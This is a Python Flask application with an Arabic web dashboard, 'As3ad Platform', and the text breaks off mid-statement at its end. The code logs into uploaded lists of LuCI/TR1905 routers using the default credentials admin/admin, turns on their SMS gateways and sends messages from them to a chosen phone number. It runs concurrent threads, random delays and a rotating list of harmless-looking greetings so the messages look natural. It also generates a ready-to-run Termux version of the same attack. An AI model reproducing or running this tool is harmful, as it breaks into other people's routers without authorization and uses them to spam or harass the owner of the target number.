#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
As3ad Platform - Router SMS Sender
منصة إرسال SMS عبر راوترات TR1905 / LuCI
"""

import os
import json
import time
import random
import threading
import queue
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from flask import Flask, request, render_template_string, session, redirect, url_for, Response, jsonify

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    pass

app = Flask(__name__)
app.secret_key = "As3ad_Enterprise_Secret_2024"

# ====================== ملفات النظام ======================
SETTINGS_FILE = "settings.json"
TARGETS_FILE = "targets.txt"
TEXTS_FILE = "texts.txt"
CHECKED_FILE = "sms_checked.txt"
SUCCESS_FILE = "sms_success.txt"
JOB_STATUS_FILE = "job_status.json"

# ====================== إعدادات افتراضية ======================
DEFAULT_SMS_USER = "smsuser"
DEFAULT_SMS_PASS = "123456"
DEFAULT_ROUTER_USER = "admin"
DEFAULT_ROUTER_PASS = "admin"

# نصوص جاهزة حقيقية ومتغيرة (عربية + مختلطة طبيعية)
READY_TEXTS = [
    "السلام عليكم، كيف حالك؟",
    "صباح الخير، أتمنى لك يوماً سعيداً",
    "مساء الخير، كيف الأمور معك؟",
    "مرحبا، مشتاقين لك",
    "أهلاً، كيف الصحة؟",
    "وعليكم السلام ورحمة الله",
    "تمام الحمد لله، وأنت؟",
    "إن شاء الله بخير",
    "الله يعطيك العافية",
    "تسلم، كيف العائلة؟",
    "كل شيء تمام؟",
    "وينك من زمان",
    "نورت",
    "الله يحفظك",
    "بارك الله فيك",
    "كيف الشغل؟",
    "إن شاء الله الأيام الجاية أحسن",
    "ولا يهمك",
    "أي خدمة؟",
    "تحت أمرك",
    "الله يسهل أمرك",
    "صحتين",
    "يا هلا وسهلا",
    "منور الدنيا",
    "كيف الدراسة؟",
    "الله يقويك",
    "دمت بخير",
    "تحياتي لك",
    "يسعد مساك",
    "يسعد صباحك",
    "شو أخبارك؟",
    "كل عام وأنت بخير",
    "فرصة سعيدة",
    "مع السلامة",
    "إلى اللقاء",
    "Good morning, how are you?",
    "Hi, hope you're doing well",
    "Hello, just checking in",
    "Hey, long time no see",
    "Thanks, appreciate it",
    "Alright, take care",
    "Have a nice day",
    "See you soon",
    "Best regards",
    "Take care of yourself",
]

# حالة المهمة الحالية (في الذاكرة + ملف)
job_lock = threading.Lock()
current_job = {
    "running": False,
    "stop_requested": False,
    "total": 0,
    "done": 0,
    "success": 0,
    "failed": 0,
    "current_target": "",
    "started_at": None,
    "messages_per_ip": 1,
    "workers": 4,
    "delay_min": 8,
    "delay_max": 18,
    "phone": "",
    "use_ready_texts": True,
}

# ====================== دوال مساعدة ======================

def load_json(path, default=None):
    if default is None:
        default = {}
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            pass
    return default

def save_json(path, data):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)

def load_lines(path):
    if not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]

def append_line(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        try:
            os.fsync(f.fileno())
        except Exception:
            pass

def normalize_target(target):
    target = target.strip()
    if not target:
        return None
    if ":" in target:
        host, port = target.rsplit(":", 1)
        return f"{host.strip()}:{port.strip()}"
    return f"{target.strip()}:443"

def load_checked():
    s = set()
    for line in load_lines(CHECKED_FILE):
        key = line.split("|")[0].strip()
        n = normalize_target(key)
        if n:
            s.add(n)
    return s

def load_success_count():
    return len(load_lines(SUCCESS_FILE))

# ====================== منطق الراوتر ======================

def router_login(session, host, port):
    for protocol in ("https", "http"):
        try:
            base = f"{protocol}://{host}:{port}"
            url = f"{base}/cgi-bin/luci"
            data = {
                "luci_username": DEFAULT_ROUTER_USER,
                "luci_password": DEFAULT_ROUTER_PASS
            }
            headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": base,
                "Referer": url,
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"
            }
            r = session.post(url, data=data, headers=headers, timeout=12, allow_redirects=False)
            if r.status_code in (301, 302):
                loc = r.headers.get("Location", "")
                if "stok=" in loc:
                    stok = loc.split("stok=")[1].split("/")[0].split(";")[0]
                    return protocol, stok
            if r.status_code == 200 and "stok=" in r.url:
                stok = r.url.split("stok=")[1].split("/")[0]
                return protocol, stok
        except Exception:
            continue
    return None, None

def enable_sms_gateway(session, protocol, host, port, stok):
    base = f"{protocol}://{host}:{port}"
    url = f"{base}/cgi-bin/luci/;stok={stok}/admin/services/sms/smsgateway"
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Origin": base,
        "Referer": url + "/",
    }
    try:
        session.get(url + "/", headers=headers, timeout=10)
    except Exception:
        pass

    # multipart
    try:
        files = {
            "cbi.submit": (None, "1"),
            "cbi.cbe.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.username": (None, DEFAULT_SMS_USER),
            "cbid.sms.gateway.password": (None, DEFAULT_SMS_PASS),
            "cbi.apply": (None, "Save & Apply")
        }
        r = session.post(url, files=files, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass

    # form-urlencoded fallback
    try:
        data = {
            "cbi.submit": "1",
            "cbi.cbe.sms.gateway.enabled": "1",
            "cbid.sms.gateway.enabled": "1",
            "cbid.sms.gateway.username": DEFAULT_SMS_USER,
            "cbid.sms.gateway.password": DEFAULT_SMS_PASS,
            "cbi.apply": "Save & Apply"
        }
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        r = session.post(url, data=data, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass
    return False

def send_sms(session, protocol, host, port, phone, text):
    url = f"{protocol}://{host}:{port}/cgi-bin/sms_send"
    params = {
        "username": DEFAULT_SMS_USER,
        "password": DEFAULT_SMS_PASS,
        "number": phone,
        "text": text
    }
    try:
        r = session.get(url, params=params, timeout=12)
        return r.status_code == 200, (r.text or "")[:120]
    except Exception as e:
        return False, str(e)[:120]

def process_one_target(target, phone, messages_per_ip, delay_min, delay_max, texts_list, stop_event):
    """معالجة راوتر واحد"""
    full = normalize_target(target)
    if not full:
        return full, False, "INVALID TARGET"

    host, port = full.split(":")
    session = requests.Session()
    session.verify = False

    protocol, stok = router_login(session, host, port)
    if not stok:
        return full, False, "LOGIN FAIL"

    if not enable_sms_gateway(session, protocol, host, port, stok):
        time.sleep(1)
        if not enable_sms_gateway(session, protocol, host, port, stok):
            return full, False, "GATEWAY FAIL"

    time.sleep(1.5)

    success_count = 0
    for i in range(messages_per_ip):
        if stop_event.is_set():
            break
        text = random.choice(texts_list) if texts_list else f"Msg-{i+1}"
        ok, resp = send_sms(session, protocol, host, port, phone, text)
        if ok:
            success_count += 1
        # تأخير طبيعي
        delay = random.uniform(delay_min, delay_max)
        time.sleep(delay)

    if success_count > 0:
        return full, True, f"SENT {success_count}/{messages_per_ip}"
    return full, False, "SMS FAIL"

# ====================== تشغيل المهمة ======================

def run_job(phone, messages_per_ip, workers, delay_min, delay_max, use_ready_texts):
    global current_job

    stop_event = threading.Event()
    current_job["stop_requested"] = False
    current_job["running"] = True
    current_job["started_at"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    current_job["phone"] = phone
    current_job["messages_per_ip"] = messages_per_ip
    current_job["workers"] = workers
    current_job["delay_min"] = delay_min
    current_job["delay_max"] = delay_max
    current_job["use_ready_texts"] = use_ready_texts
    current_job["done"] = 0
    current_job["success"] = 0
    current_job["failed"] = 0

    # تحميل الأهداف
    all_targets = load_lines(TARGETS_FILE)
    already = load_checked()
    remaining = []
    for t in all_targets:
        key = normalize_target(t)
        if key and key not in already:
            remaining.append(t)

    current_job["total"] = len(remaining)
    save_json(JOB_STATUS_FILE, current_job)

    if not remaining:
        current_job["running"] = False
        save_json(JOB_STATUS_FILE, current_job)
        return

    # النصوص
    if use_ready_texts:
        texts_list = READY_TEXTS[:]
    else:
        texts_list = load_lines(TEXTS_FILE)
        if not texts_list:
            texts_list = READY_TEXTS[:]

    def worker_wrapper(target):
        if current_job.get("stop_requested"):
            stop_event.set()
            return None
        current_job["current_target"] = target
        result = process_one_target(
            target, phone, messages_per_ip,
            delay_min, delay_max, texts_list, stop_event
        )
        return result

    try:
        with ThreadPoolExecutor(max_workers=workers) as executor:
            futures = {executor.submit(worker_wrapper, t): t for t in remaining}
            for future in as_completed(futures):
                if current_job.get("stop_requested"):
                    stop_event.set()
                    break
                result = future.result()
                if result is None:
                    continue
                target, ok, msg = result
                append_line(CHECKED_FILE, target)
                current_job["done"] += 1
                if ok:
                    current_job["success"] += 1
                    append_line(SUCCESS_FILE, f"{target} | {msg}")
                else:
                    current_job["failed"] += 1
                save_json(JOB_STATUS_FILE, current_job)
    except Exception as e:
        current_job["current_target"] = f"ERROR: {e}"
    finally:
        current_job["running"] = False
        current_job["current_target"] = ""
        save_json(JOB_STATUS_FILE, current_job)

# ====================== الواجهة ======================

LOGIN_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | Login</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:rgba(15,23,42,.85);--primary:#00f0ff;--text:#e2e8f0;--muted:#64748b;--danger:#f43f5e;--border:rgba(0,240,255,.2)}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);display:flex;justify-content:center;align-items:center;height:100vh;background-image:radial-gradient(circle at 10% 20%,rgba(0,240,255,.12) 0%,transparent 40%),radial-gradient(circle at 90% 80%,rgba(16,185,129,.08) 0%,transparent 40%)}
.box{background:var(--panel);backdrop-filter:blur(20px);padding:45px 35px;border-radius:22px;box-shadow:0 25px 50px rgba(0,0,0,.5),inset 0 0 0 1px var(--border);width:100%;max-width:400px;text-align:center}
.logo{font-size:42px;margin-bottom:12px;filter:drop-shadow(0 0 10px var(--primary))}
h2{font-weight:900;font-size:26px;margin-bottom:6px}
.sub{color:var(--muted);margin-bottom:28px;font-size:14px;font-weight:600}
.ig{margin-bottom:16px;text-align:right}
label{display:block;margin-bottom:6px;font-size:13px;color:#94a3b8;font-weight:700}
input{width:100%;padding:14px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:11px;color:#fff;outline:none;font-size:15px}
input:focus{border-color:var(--primary);box-shadow:0 0 12px rgba(0,240,255,.2)}
button{width:100%;padding:15px;background:var(--primary);color:#000;border:none;border-radius:11px;font-size:16px;font-weight:900;cursor:pointer;margin-top:8px}
button:hover{opacity:.9;transform:translateY(-1px)}
.err{color:var(--danger);background:rgba(244,63,94,.1);padding:10px;border-radius:8px;margin-bottom:16px;font-size:13px;border:1px solid rgba(244,63,94,.3)}
</style>
</head>
<body>
<div class="box">
<div class="logo">⚡</div>
<h2>As3ad Platform</h2>
<p class="sub">نظام إرسال SMS عبر الراوترات</p>
{% if error %}<div class="err">{{ error }}</div>{% endif %}
<form method="POST">
<div class="ig"><label>اسم المستخدم</label><input type="text" name="username" required autocomplete="off"></div>
<div class="ig"><label>كلمة المرور</label><input type="password" name="password" required></div>
<button type="submit">دخول</button>
</form>
</div>
</body>
</html>
"""

DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | SMS Sender</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:#0f172a;--primary:#00f0ff;--success:#10b981;--danger:#f43f5e;--warning:#f59e0b;--text:#e2e8f0;--muted:#64748b;--border:#1e293b}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);min-height:100vh}
.top{background:var(--panel);border-bottom:1px solid var(--border);padding:16px 24px;display:flex;justify-content:space-between;align-items:center}
.brand{font-size:22px;font-weight:900;display:flex;align-items:center;gap:8px}
.brand span{color:var(--primary);filter:drop-shadow(0 0 6px var(--primary))}
.logout{color:var(--danger);text-decoration:none;font-weight:700;font-size:14px}
.wrap{max-width:960px;margin:0 auto;padding:28px 18px}
h1{font-size:24px;font-weight:900;margin-bottom:22px}
.card{background:var(--panel);border:1px solid var(--border);border-radius:16px;padding:24px;margin-bottom:20px}
.card-title{font-size:17px;font-weight:800;margin-bottom:18px;padding-bottom:12px;border-bottom:1px solid var(--border)}
.fg{margin-bottom:16px}
label{display:block;margin-bottom:7px;font-size:13px;color:var(--muted);font-weight:700}
input,select,textarea{width:100%;padding:12px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:10px;color:#fff;outline:none;font-size:14px}
input:focus,select:focus,textarea:focus{border-color:var(--primary)}
textarea{min-height:90px;resize:vertical;direction:ltr;text-align:left;font-family:monospace}
.row{display:grid;grid-template-columns:1fr 1fr;gap:14px}
.btn{padding:13px 18px;border:none;border-radius:10px;font-weight:800;cursor:pointer;font-size:14px;display:inline-flex;align-items:center;gap:8px;transition:.2s}
.btn-p{background:var(--primary);color:#000}
.btn-s{background:var(--success);color:#fff}
.btn-d{background:var(--danger);color:#fff}
.btn-w{background:var(--warning);color:#000}
.btn:disabled{opacity:.45;cursor:not-allowed}
.btns{display:flex;flex-wrap:wrap;gap:10px;margin-top:12px}
.stat{display:grid;grid-template-columns:repeat(4,1fr);gap:12px;margin-bottom:18px}
.stat-box{background:rgba(0,0,0,.35);border:1px solid var(--border);border-radius:12px;padding:14px;text-align:center}
.stat-box .n{font-size:22px;font-weight:900;color:var(--primary)}
.stat-box .l{font-size:12px;color:var(--muted);margin-top:4px}
.info{background:rgba(0,240,255,.05);border:1px solid rgba(0,240,255,.18);border-radius:10px;padding:14px;font-size:13px;line-height:1.7;margin-bottom:16px}
.ok{color:var(--success)}.fail{color:var(--danger)}
.progress-bar{height:8px;background:#1e293b;border-radius:4px;overflow:hidden;margin:12px 0}
.progress-bar div{height:100%;background:var(--primary);transition:width .3s}
@media(max-width:700px){.row,.stat{grid-template-columns:1fr 1fr}.stat{grid-template-columns:1fr 1fr}}
</style>
</head>
<body>
<div class="top">
  <div class="brand"><span>⚡</span> As3ad SMS</div>
  <a href="/logout" class="logout">خروج</a>
</div>

<div class="wrap">
  <h1>إرسال SMS عبر الراوترات</h1>

  <div class="stat">
    <div class="stat-box"><div class="n" id="sTotal">0</div><div class="l">إجمالي المتبقي</div></div>
    <div class="stat-box"><div class="n" id="sDone">0</div><div class="l">تم فحصه</div></div>
    <div class="stat-box"><div class="n ok" id="sSuccess">0</div><div class="l">ناجح</div></div>
    <div class="stat-box"><div class="n fail" id="sFailed">0</div><div class="l">فشل</div></div>
  </div>
  <div class="progress-bar"><div id="prog" style="width:0%"></div></div>
  <div class="info" id="statusLine">الحالة: جاهز</div>

  <!-- رفع الأهداف -->
  <div class="card">
    <div class="card-title">1) ملف العناوين (IP:Port)</div>
    <div class="fg">
      <label>ارفع ملف .txt (كل سطر ip:port)</label>
      <input type="file" id="targetsFile" accept=".txt">
    </div>
    <div class="fg">
      <label>أو الصق العناوين هنا</label>
      <textarea id="targetsPaste" placeholder="192.168.1.1:443&#10;10.0.0.5:8443"></textarea>
    </div>
    <button class="btn btn-p" onclick="saveTargets()">💾 حفظ العناوين</button>
    <span id="targetsInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
  </div>

  <!-- النصوص -->
  <div class="card">
    <div class="card-title">2) نصوص الرسائل</div>
    <div class="fg">
      <label>
        <input type="radio" name="textMode" value="ready" checked onchange="toggleTextMode()"> استخدام النصوص الجاهزة (متنوعة وحقيقية)
      </label>
      <label style="margin-top:8px">
        <input type="radio" name="textMode" value="file" onchange="toggleTextMode()"> رفع ملف نصوص (كل سطر = رسالة)
      </label>
    </div>
    <div class="fg" id="textFileBox" style="display:none">
      <input type="file" id="textsFile" accept=".txt">
      <button class="btn btn-p" style="margin-top:10px" onclick="saveTexts()">💾 حفظ النصوص</button>
    </div>
  </div>

  <!-- الإعدادات -->
  <div class="card">
    <div class="card-title">3) إعدادات الإرسال</div>
    <div class="row">
      <div class="fg">
        <label>رقم الهاتف المستلم (دولي)</label>
        <input type="text" id="phone" placeholder="+9725xxxxxxxx" dir="ltr" style="text-align:left">
      </div>
      <div class="fg">
        <label>عدد الرسائل لكل IP</label>
        <input type="number" id="msgPerIp" value="1" min="1" max="20">
      </div>
    </div>
    <div class="row">
      <div class="fg">
        <label>عدد الثريدات المتزامنة (3-8)</label>
        <input type="number" id="workers" value="4" min="1" max="8">
      </div>
      <div class="fg">
        <label>تأخير بين الرسائل (ثانية)</label>
        <div style="display:flex;gap:8px">
          <input type="number" id="delayMin" value="8" min="3" max="60" placeholder="من">
          <input type="number" id="delayMax" value="18" min="5" max="90" placeholder="إلى">
        </div>
      </div>
    </div>
  </div>

  <!-- التحكم -->
  <div class="card">
    <div class="card-title">4) التحكم</div>
    <div class="btns">
      <button class="btn btn-s" id="btnStart" onclick="startJob()">▶ تشغيل / استئناف</button>
      <button class="btn btn-d" id="btnStop" onclick="stopJob()" disabled>⏹ إيقاف</button>
      <button class="btn btn-w" onclick="resetProgress()">↺ تصفير التقدم</button>
      <button class="btn btn-p" onclick="downloadTermux()">⬇ تنزيل سكربت Termux</button>
      <button class="btn btn-p" onclick="downloadSuccess()">⬇ تحميل النتائج الناجحة</button>
    </div>
  </div>
</div>

<script>
function toggleTextMode(){
  const mode = document.querySelector('input[name="textMode"]:checked').value;
  document.getElementById('textFileBox').style.display = mode === 'file' ? 'block' : 'none';
}

async function saveTargets(){
  const file = document.getElementById('targetsFile').files[0];
  const paste = document.getElementById('targetsPaste').value;
  const fd = new FormData();
  if(file) fd.append('file', file);
  fd.append('paste', paste);
  const r = await fetch('/api/save-targets', {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('targetsInfo').innerText = d.message || '';
  refreshStatus();
}

async function saveTexts(){
  const file = document.getElementById('textsFile').files[0];
  if(!file){ alert('اختر ملف'); return; }
  const fd = new FormData();
  fd.append('file', file);
  const r = await fetch('/api/save-texts', {method:'POST', body:fd});
  const d = await r.json();
  alert(d.message || 'تم');
}

async function startJob(){
  const phone = document.getElementById('phone').value.trim();
  if(!phone){ alert('أدخل رقم الهاتف'); return; }
  const body = {
    phone,
    messages_per_ip: parseInt(document.getElementById('msgPerIp').value)||1,
    workers: parseInt(document.getElementById('workers').value)||4,
    delay_min: parseInt(document.getElementById('delayMin').value)||8,
    delay_max: parseInt(document.getElementById('delayMax').value)||18,
    use_ready_texts: document.querySelector('input[name="textMode"]:checked').value === 'ready'
  };
  const r = await fetch('/api/start', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(body)});
  const d = await r.json();
  if(!r.ok){ alert(d.error||'خطأ'); return; }
  document.getElementById('btnStart').disabled = true;
  document.getElementById('btnStop').disabled = false;
  pollStatus();
}

async function stopJob(){
  await fetch('/api/stop', {method:'POST'});
  document.getElementById('btnStart').disabled = false;
  document.getElementById('btnStop').disabled = true;
}

async function resetProgress(){
  if(!confirm('تصفير كل التقدم؟')) return;
  await fetch('/api/reset', {method:'POST'});
  refreshStatus();
}

function downloadTermux(){
  window.location.href = '/api/termux-script';
}
function downloadSuccess(){
  window.location.href = '/api/download-success';
}

async function refreshStatus(){
  const r = await fetch('/api/status');
  const d = await r.json();
  document.getElementById('sTotal').innerText = d.total || 0;
  document.getElementById('sDone').innerText = d.done || 0;
  document.getElementById('sSuccess').innerText = d.success || 0;
  document.getElementById('sFailed').innerText = d.failed || 0;
  const pct = d.total ? Math.round((d.done / d.total)*100) : 0;
  document.getElementById('prog').style.width = pct + '%';
  let line = d.running ? '🟡 يعمل الآن' : '⚪ متوقف';
  if(d.current_target) line += ' | ' + d.current_target;
  if(d.started_at) line += ' | بدأ: ' + d.started_at;
  document.getElementById('statusLine').innerText = line;
  document.getElementById('btnStart').disabled = !!d.running;
  document.getElementById('btnStop').disabled = !d.running;
}

let pollTimer = null;
function pollStatus(){
  refreshStatus();
  if(pollTimer) clearInterval(pollTimer);
  pollTimer = setInterval(async ()=>{
    await refreshStatus();
    const r = await fetch('/api/status');
    const d = await r.json();
    if(!d.running){
      clearInterval(pollTimer);
      document.getElementById('btnStart').disabled = false;
      document.getElementById('btnStop').disabled = true;
    }
  }, 3000);
}

refreshStatus();
</script>
</body>
</html>
"""

# ====================== المسارات ======================

@app.route("/")
def index():
    if not session.get("logged_in"):
        return redirect(url_for("login"))
    return render_template_string(DASHBOARD_HTML)

@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if request.form.get("username") == "As3ad" and request.form.get("password") == "As3ad":
            session["logged_in"] = True
            return redirect(url_for("index"))
        error = "بيانات الدخول غير صحيحة"
    return render_template_string(LOGIN_HTML, error=error)

@app.route("/logout")
def logout():
    session.pop("logged_in", None)
    return redirect(url_for("login"))

@app.route("/api/save-targets", methods=["POST"])
def api_save_targets():
    lines = []
    f = request.files.get("file")
    if f and f.filename:
        content = f.read().decode("utf-8", errors="ignore")
        lines.extend([l.strip() for l in content.splitlines() if l.strip()])
    paste = request.form.get("paste", "")
    if paste:
        lines.extend([l.strip() for l in paste.splitlines() if l.strip()])
    # تنظيف
    cleaned = []
    for l in lines:
        n = normalize_target(l)
        if n:
            cleaned.append(n)
    cleaned = list(dict.fromkeys(cleaned))  # إزالة تكرار
    with open(TARGETS_FILE, "w", encoding="utf-8") as fh:
        fh.write("\n".join(cleaned) + "\n")
    return jsonify({"message": f"تم حفظ {len(cleaned)} عنوان", "count": len(cleaned)})

@app.route("/api/save-texts", methods=["POST"])
def api_save_texts():
    f = request.files.get("file")
    if not f:
        return jsonify({"message": "لا يوجد ملف"}), 400
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    with open(TEXTS_FILE, "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return jsonify({"message": f"تم حفظ {len(lines)} نص"})

@app.route("/api/start", methods=["POST"])
def api_start():
    if current_job.get("running"):
        return jsonify({"error": "المهمة تعمل بالفعل"}), 400
    data = request.json or {}
    phone = (data.get("phone") or "").strip()
    if not phone:
        return jsonify({"error": "رقم الهاتف مطلوب"}), 400
    if not os.path.exists(TARGETS_FILE) or not load_lines(TARGETS_FILE):
        return jsonify({"error": "لا يوجد عناوين. احفظ ملف IP:Port أولاً"}), 400

    messages_per_ip = max(1, min(20, int(data.get("messages_per_ip", 1))))
    workers = max(1, min(8, int(data.get("workers", 4))))
    delay_min = max(3, int(data.get("delay_min", 8)))
    delay_max = max(delay_min + 1, int(data.get("delay_max", 18)))
    use_ready = bool(data.get("use_ready_texts", True))

    t = threading.Thread(
        target=run_job,
        args=(phone, messages_per_ip, workers, delay_min, delay_max, use_ready),
        daemon=True
    )
    t.start()
    return jsonify({"status": "started"})

@app.route("/api/stop", methods=["POST"])
def api_stop():
    current_job["stop_requested"] = True
    save_json(JOB_STATUS_FILE, current_job)
    return jsonify({"status": "stopping"})

@app.route("/api/reset", methods=["POST"])
def api_reset():
    for f in (CHECKED_FILE, SUCCESS_FILE, JOB_STATUS_FILE):
        if os.path.exists(f):
            os.remove(f)
    current_job.update({
        "running": False, "stop_requested": False,
        "total": 0, "done": 0, "success": 0, "failed": 0,
        "current_target": "", "started_at": None
    })
    return jsonify({"status": "reset"})

@app.route("/api/status")
def api_status():
    # دمج مع الملف إن وجد
    disk = load_json(JOB_STATUS_FILE, {})
    status = {**current_job, **{k: disk.get(k, current_job.get(k)) for k in current_job}}
    # تحديث الأرقام من الملفات
    status["success"] = load_success_count()
    already = load_checked()
    all_t = load_lines(TARGETS_FILE)
    remaining = [t for t in all_t if normalize_target(t) not in already]
    if not status.get("running"):
        status["total"] = len(remaining)
        status["done"] = len(already)
    return jsonify(status)

@app.route("/api/download-success")
def api_download_success():
    if not os.path.exists(SUCCESS_FILE):
        return "لا توجد نتائج", 404
    with open(SUCCESS_FILE, "r", encoding="utf-8") as f:
        content = f.read()
    return Response(
        content,
        mimetype="text/plain",
        headers={"Content-Disposition": "attachment;filename=sms_success.txt"}
    )

@app.route("/api/termux-script")
def api_termux_script():
    """توليد سكربت Termux جاهز بنفس الإعدادات الحالية"""
    phone = current_job.get("phone") or "+972500000000"
    msg_per = current_job.get("messages_per_ip", 1)
    workers = current_job.get("workers", 4)
    dmin = current_job.get("delay_min", 8)
    dmax = current_job.get("delay_max", 18)

    script = f'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# As3ad SMS Sender - Termux Version
# تم توليده تلقائياً من المنصة

import os, sys, time, random, threading
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import requests, urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    print("pip install requests urllib3")
    sys.exit(1)

PHONE = "{phone}"
MSG_PER_IP = {msg_per}
WORKERS = {workers}
DELAY_MIN = {dmin}
DELAY_MAX = {dmax}
ROUTER_USER = "admin"
ROUTER_PASS = "admin"
SMS_USER = "smsuser"
SMS_PASS = "123456"
TARGETS_FILE = "targets.txt"
CHECKED_FILE = "sms_checked.txt"
SUCCESS_FILE = "sms_success.txt"

READY_TEXTS = {json.dumps(READY_TEXTS, ensure_ascii=False)}

def normalize(t):
    t = t.strip()
    if not t: return None
    if ":" in t:
        h,p = t.rsplit(":",1)
        return f"{{h.strip()}}:{{p.strip()}}"
    return f"{{t.strip()}}:443"

def load_lines(path):
    if not os.path.exists(path): return []
    with open(path,"r",encoding="utf-8",errors="ignore") as f:
        return [l.strip() for l in f if l.strip() and not l.startswith("#")]

def append(path, line):
    with open(path,"a",encoding="utf-8") as f:
        f.write(line+"\\n"); f.flush()
        try: os.fsync(f.fileno())
        except: pass

def load_checked():
    s=set()
    for l in load_lines(CHECKED_FILE):
        k=l.split("|")[0].strip()
        n=normalize(k)
        if n: s.add(n)
    return s

def login(session, host, port):
    for proto in ("https","http"):
        try:
            base=f"{{proto}}://{{host}}:{{port}}"
            url=f"{{base}}/cgi-bin/luci"
            r=session.post(url, data={{"luci_username":ROUTER_USER,"luci_password":ROUTER_PASS}},
                headers={{"Content-Type":"application/x-www-form-urlencoded","Origin":base,"Referer":url}},
                timeout=12, allow_redirects=False, verify=False)
            if r.status_code in (301,302):
                loc=r.headers.get("Location","")
                if "stok=" in loc:
                    return proto, loc.split("stok=")[1].split("/")[0].split(";")[0]
            if r.status_code==200 and "stok=" in r.url:
                return proto, r.url.split("stok=")[1].split("/")[0]
        except: continue
    return None, None

def enable_gw(session, proto, host, port, stok):
    base=f"{{proto}}://{{host}}:{{port}}"
    url=f"{{base}}/cgi-bin/luci/;stok={{stok}}/admin/services/sms/smsgateway"
    try: session.get(url+"/", timeout=8, verify=False)
    except: pass
    try:
        files={{"cbi.submit":(None,"1"),"cbi.cbe.sms.gateway.enabled":(None,"1"),
               "cbid.sms.gateway.enabled":(None,"1"),"cbid.sms.gateway.username":(None,SMS_USER),
               "cbid.sms.gateway.password":(None,SMS_PASS),"cbi.apply":(None,"Save & Apply")}}
        r=session.post(url, files=files, timeout=15, verify=False)
        if r.status_code==200: return True
    except: pass
    try:
        data={{"cbi.submit":"1","cbi.cbe.sms.gateway.enabled":"1","cbid.sms.gateway.enabled":"1",
              "cbid.sms.gateway.username":SMS_USER,"cbid.sms.gateway.password":SMS_PASS,"cbi.apply":"Save & Apply"}}
        r=session.post(url, data=data, headers={{"Content-Type":"application/x-www-form-urlencoded"}}, timeout=15, verify=False)
        if r.status_code==200: return True
    except: pass
    return False

def send_sms(session, proto, host, port, text):
    url=f"{{proto}}://{{host}}:{{port}}/cgi-bin/sms_send"
    try:
        r=session.get(url, params={{"username":SMS_USER,"password":SMS_PASS,"number":PHONE,"text":text}}, timeout=12, verify=False)
        return r.status_code==200
    except: return False

def process(target):
    full=normalize(target)
    if not full: return full, False, "INVALID"
    host,port=full.split(":")
    s=requests.Session(); s.verify=False
    proto,stok=login(s,host,port)
    if not stok: return full, False, "LOGIN FAIL"
    if not enable_gw(s,proto,host,port,stok):
        time.sleep(1)
        if not enable_gw(s,proto,host,port,stok):
            return full, False, "GATEWAY FAIL"
    time.sleep(1.2)
    ok_c=0
    for i in range(MSG_PER_IP):
        text=random.choice(READY_TEXTS)
        if send_sms(s,proto,host,port,text): ok_c+=1
        time.sleep(random.uniform(DELAY_MIN, DELAY_MAX))
    if ok_c>0: return full, True, f"SENT {{ok_c}}/{{MSG_PER_IP}}"
    return full, False, "SMS FAIL"

def main():
    if not os.path.exists(TARGETS_FILE):
        print("حط ملف targets.txt"); return
    all_t=load_lines(TARGETS_FILE)
    done=load_checked()
    rem=[t for t in all_t if normalize(t) not in done]
    print(f"إجمالي: {{len(all_t)}} | تم: {{len(done)}} | متبقي: {{len(rem)}}")
    if not rem: print("ما في شيء"); return
    succ=0
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        futs=[ex.submit(process,t) for t in rem]
        for fut in as_completed(futs):
            t,ok,msg=fut.result()
            append(CHECKED_FILE, t)
            if ok:
                succ+=1
                append(SUCCESS_FILE, f"{{t}} | {{msg}}")
                print(f"[+] {{t}} | {{msg}}")
            else:
                print(f"[-] {{t}} | {{msg}}")
    print(f"\\nانتهى | ناجح: {{succ}}")

if __name__=="__main__":
    main()
'''
    return Response(
        script,
        mimetype="text/x-python",
